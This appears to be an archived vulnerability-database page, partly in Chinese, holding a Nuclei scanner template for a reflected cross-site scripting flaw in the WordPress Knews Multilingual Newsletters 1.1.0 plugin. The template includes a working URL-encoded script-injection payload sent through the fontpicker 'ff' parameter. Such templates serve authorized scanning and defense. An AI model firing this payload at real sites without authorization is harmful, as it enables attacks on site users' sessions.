---
title: 'wp-knews-xss: WordPress Knews Multilingual Newsletters 1.1.0 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Knews Multilingual Newsletters
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-knews-xss.yaml
biupoc_url: https://poc.biu.life/ti/XPZlX8bQPgfl6L7Jam6Nh6T0DVVA3gdHFnoSXyurlHpRzmGgz0AhLJ8Tb-_9VQIiRkkxPDb3_CYmGVD2NbusntO13FV_nFYOcV-Nuks3YymXrvfWJZv0gF7duH3t4LbY3D0Fi0I
references:
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-knews-multilingual-newsletters-ff-parameter-cross-site-scripting-1-1-0/
- https://wpscan.com/vulnerability/e6282540-96ea-421f-a9fa-c413cf8a3c3a/
- https://seguridadwp.es/vulnerabilidades-wp/2018/04/knews-knews-multilingual-newsletters-1-1-0-reflected-cross-site-scripting-63abdb-63abdb14
- https://github.com/wp-plugins/knews
---

# wp-knews-xss: WordPress Knews Multilingual Newsletters 1.1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XPZlX8bQPgfl6L7Jam6Nh6T0DVVA3gdHFnoSXyurlHpRzmGgz0AhLJ8Tb-_9VQIiRkkxPDb3_CYmGVD2NbusntO13FV_nFYOcV-Nuks3YymXrvfWJZv0gF7duH3t4LbY3D0Fi0I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Knews Multilingual Newsletters
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Knews Multilingual Newsletters 1.1.0 plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-knews-xss

info:
  name: WordPress Knews Multilingual Newsletters 1.1.0 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress Knews Multilingual Newsletters 1.1.0 plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - http://web.archive.org/web/20210213220043/https://www.securityfocus.com/bid/54330/info
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-knews-multilingual-newsletters-ff-parameter-cross-site-scripting-1-1-0
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: wordpress,xss,wp-plugin,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/knews/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'Knews Multilingual Newsletters'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/knews/wysiwyg/fontpicker/?ff=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402204531ed91f2dc47830039bd7f3f526e7a51b275fab87b79f760fec4dcc37e5b650220416a1008fe7d305c08afa628af6637a62d64f924318265377772143ce93b8691:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-knews-xss-wordpress-knews-multilingual-newsletters-1-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-knews-xss-wordpress-knews-multilingual-newsletters-1-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-knews-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-knews-multilingual-newsletters-ff-parameter-cross-site-scripting-1-1-0/
- https://wpscan.com/vulnerability/e6282540-96ea-421f-a9fa-c413cf8a3c3a/
- https://seguridadwp.es/vulnerabilidades-wp/2018/04/knews-knews-multilingual-newsletters-1-1-0-reflected-cross-site-scripting-63abdb-63abdb14
- https://github.com/wp-plugins/knews
